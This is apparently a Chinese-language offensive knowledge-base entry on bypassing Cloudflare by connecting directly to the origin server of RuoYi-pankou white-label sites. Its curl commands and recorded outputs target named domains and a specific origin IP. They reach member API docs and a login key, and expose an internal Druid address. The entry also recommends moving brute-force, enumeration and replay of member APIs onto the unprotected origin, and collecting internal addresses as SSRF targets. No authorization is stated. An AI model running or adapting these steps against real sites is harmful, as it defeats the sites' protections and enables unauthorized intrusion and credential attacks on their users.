# Cloudflare 前置站点的源站直连暴露：绕过全部边缘 WAF/挑战/限速（RuoYi-pankou 白标站群）

> 关联通用技法：kb `cf-origin-direct-connect-bypass-path-rule-webfg-sgv`（id 784，--resolve/--connect-to 原理与四步判定）
> 关联同产品条目：kb `ruoyi-pankou-colorful-getcolorful-unauth-lottery-config`（id 1118，会员接口未授权读取）、kb `druid-302-location-rfc1918-multi-instance-prefix-strip`（id 1141，Druid 302 泄露内网实例）
> 本文只讲"源站暴露/边缘旁路"这一层，不重复上面两条的利用细节。

## 1. 前置条件

- 目标站点（例子：b.cc，含白标域 0001b.cc）公网解析到 Cloudflare，边缘有 WAF / 人机挑战 / 速率限制。
- 已获得疑似源站 IP（本文例：34.125.18.24）。获取途径（按可靠性排序）：
  1. 历史 DNS / 被动 DNS（域名历史解析记录里 CF 之前的 A 记录）；
  2. FOFA `domain="<域名>"` 与 `icon_hash=<favicon hash>` 交叉（同一 favicon 的裸 IP 记录）；
  3. 证书 SAN 反查 + 子域逐个解析，找出落在非 CF 网段的那个。
- 客户端能直连公网 80；**本机有 HTTP 代理/代理池时必须加 `--noproxy '*'`**，否则代理按 Host 分流，`--resolve` 失效或拿到代理页。
- 若代理无法关闭，改用 `--connect-to <域名>:80:<源站IP>:80`（保持 Host 与 SNI 都是真实域名）。

## 2. 复现步骤与判据

设 `T=b.cc`、`O=34.125.18.24`。

### 2.1 基线：走边缘（证明前面确实是 Cloudflare）

```bash
curl -sk --noproxy '*' -D- -o /dev/null "http://$T/"
# 期望出现 cf-ray / cf-cache-status，可能带挑战/429
```

### 2.2 直连源站：前端逐字节比对

```bash
curl -sk --noproxy '*' --resolve $T:80:$O -H "Host: $T" -D- http://$T/ -o /tmp/origin_index.html
md5sum /tmp/origin_index.html
```

命中形态（本目标实测）：

```
HTTP/1.1 200 OK
Server: nginx
Content-Length: 667
Last-Modified: Sat, 26 Sep 2026 15:22:03 GMT
ETag: "6ab7e31b-29b"
Cache-Control: no-cache, no-store, must-revalidate
Accept-Ranges: bytes
（无 cf-ray / 无 cf-cache-status / 无挑战页）
```

body 为 667B 的 Vite SPA 壳，`md5 = 7c744eb6768cae4d331c705a75326cd6`，与 CF 边缘返回逐字节一致
→ 说明同一份前端由源站 nginx 直接提供，边缘只是代理，没有任何"源站 ACL"。

判据三件套，缺一不可：
1. 200 且 `Server: nginx`；
2. 响应头**没有** `cf-ray` / `cf-cache-status`；
3. body md5 与 CF 侧相同（排除"CF 缓存页/挑战页"造成的假命中）。

### 2.3 直连后端：会员 API 全量可达

```bash
# OpenAPI 文档（注意分号是路径的一部分，必须加引号，且需 --path-as-is 或 URL 引号保护）
curl -sk --noproxy '*' --resolve $T:80:$O -H "Host: $T" \
     -D- 'http://b.cc/ruoyi-pankou/v3/api-docs;.yaml' -o /tmp/origin_openapi.json
md5sum /tmp/origin_openapi.json
```

命中形态：`HTTP/1.1 200` / `Content-Type: application/json` / `Content-Length: 16003`，
`{"openapi":"3.0.1","info":{"title":"系统模块接口文档"...}}`，
`md5 = eea89462676dbc45622d9147e18840d7`（= CF 侧逐字节相同），共 52 个 `pk-*`/会员 path。

其他可直接打通的入口（同法、同 Host）：

```bash
curl -sk --noproxy '*' --resolve $T:80:$O -H "Host: $T" -D- http://b.cc/ruoyi-pankou/login/public-key
# 200 / 474B / {"publicKey":"-----BEGIN PUBLIC KEY-----..."}  ← 会员登录 RSA 公钥，凭据信封流程的起点
```

→ 结论：直连源站可以**不受 CF 边缘 WAF/机器人防护/速率限制约束**地打同一套会员 API。
原来在边缘被挑战或限速的爆破/枚举/重放，改走源站后不再受约束（仍需自行控制频率，别把源站打挂）。

### 2.4 白标域共享同一源站（横向扩展）

```bash
curl -sk --noproxy '*' --resolve 0001b.cc:80:$O -H "Host: 0001b.cc" \
     -o /tmp/o3 -w '%{http_code} %{size_download}\n' 'http://0001b.cc/ruoyi-pankou/v3/api-docs;.yaml'
md5sum /tmp/o3
# 200 16003 / eea89462676dbc45622d9147e18840d7；首页同 667B / 7c744eb6
```

只要拿到一个白标域的同款暴露，其余白标域（同 favicon/同 API 前缀）大概率同 IP 同后端，可批量验证。

### 2.5 顺带泄露：内网 Druid 实例地址

```bash
curl -sk --noproxy '*' --resolve $T:80:$O -H "Host: $T" -D- http://b.cc/ruoyi-pankou/druid/
# HTTP/1.1 302 Found
# Location: http://10.182.0.39:9203/druid/index.html
```

本目标为 `10.182.0.39:9203`，与该产品历史泄露的 `10.182.0.36/.42/.43:9203` 不同
→ 源站直连可用于把内网后端实例清单补全（多实例部署，重复请求会落到不同实例）。
注意：302 只证明实例存在与地址泄露，**不等于 Druid 控制台可未授权访问**（详见 kb 1141 的三态判据）。

### 2.6 端口面（定界，避免误判）

```bash
curl -sk --noproxy '*' --resolve $T:443:$O -o /dev/null -w '443=%{http_code}\n' https://b.cc/   # 000
curl -s  --noproxy '*' --resolve $T:8080:$O -o /dev/null -w '8080=%{http_code}\n' http://b.cc:8080/  # 000
```

本目标源站**只有 HTTP:80**，443/8080 的 `code=000` 是 TCP 拒绝，不是漏洞不存在。

## 3. 阴性对照（防止把暴露面吹大）

| 请求（直连源站） | 回显 | 解读 |
|---|---|---|
| `GET /ruoyi-pankou/captchaImage` | 404 `{"status":404,"error":"Not Found","path":"/captchaImage"}` | Spring 真实 404，`/captchaImage` 不在该 context 下 |
| `GET /prod-api/captchaImage`、`GET /captchaImage` | 667B SPA 壳 | nginx 的 SPA fallback，**不是接口存在** |
| OpenAPI path 列表 | 仅 52 个 `pk-*`/会员 path，无 `admin/system` | 源站只有会员面，未见 RuoYi 管理后台登录面 |
| `GET /ruoyi-pankou/druid/index.html` | 200 白名单页 / 404 | 控制台存在但通常被 IP 白名单拦 |

因此定级 medium：确证的失陷面是"边缘防护整体旁路 + 源站暴露 + 内网实例地址"，不是后台接管或 RCE。
不要因为"能直连"就宣称拿到管理权限。

## 4. 失败时的常见原因

1. **本机代理没关**：`--resolve` 由系统代理处理 Host，流量仍走 CF 或返回代理页 → 必加 `--noproxy '*'`（或 `--connect-to`）。这是本类第一误报/假阴性来源。
2. **端口猜错**：源站可能只开 80（本例），全端口扫过再下"未暴露"结论。
3. **Host 写成 IP**：`curl http://<ORIGIN_IP>/` 会命中 nginx 默认 server（404/默认页），必须 `-H "Host: <真实域名>"` 且 `--resolve` 保持 SNI。
4. **只比状态码不比 md5**：CF 的挑战页/缓存页也可能 200，必须三项判据（无 cf-ray + 200 + md5 一致）。
5. **源站已加 ACL / 只允许 CF 回源段**：则直连超时或 403——这是"已修复"，不要硬报。
6. **路径里的 `;`**：`/v3/api-docs;.yaml`、`/druid/` 一类路径必须加引号，且必要时 `--path-as-is`，否则 curl 本地归一化导致假 404。

## 5. 拿到暴露后怎么用（价值点）

- 把后续所有会员 API 的枚举/爆破/重放从"走 CF"切到"直连源站"，绕开挑战与 429 限速（自身仍需限速，避免影响业务）。
- 用于验证边缘规则到底拦了什么：同一请求两边对照，可判定某 403 是"边缘规则"还是"应用真实拒绝"。
- 顺带收割内网实例地址，补全多实例拓扑，作为 SSRF/横向目标清单。

## 6. 实测记录（复现证据）

- 2026-11-14 05:2x–05:3x UTC，ARTEX 工作节点，bash + curl，`--noproxy '*'`：
  - `curl --resolve b.cc:80:34.125.18.24 -H 'Host: b.cc' http://b.cc/` → 200 / nginx / 667B / md5 `7c744eb6768cae4d331c705a75326cd6`（无 cf-ray）；
  - `GET /ruoyi-pankou/v3/api-docs;.yaml` → 200 / 16003B / md5 `eea89462676dbc45622d9147e18840d7`；
  - `GET /ruoyi-pankou/login/public-key` → 200 / 474B；
  - `GET /ruoyi-pankou/druid/` → 302 `Location: http://10.182.0.39:9203/druid/index.html`；
  - `Host: 0001b.cc` 同 IP → 667B / 16003B，md5 与 b.cc 完全一致（白标共享源站）；
  - 443 / 8080 → `code=000`（TCP 拒绝）。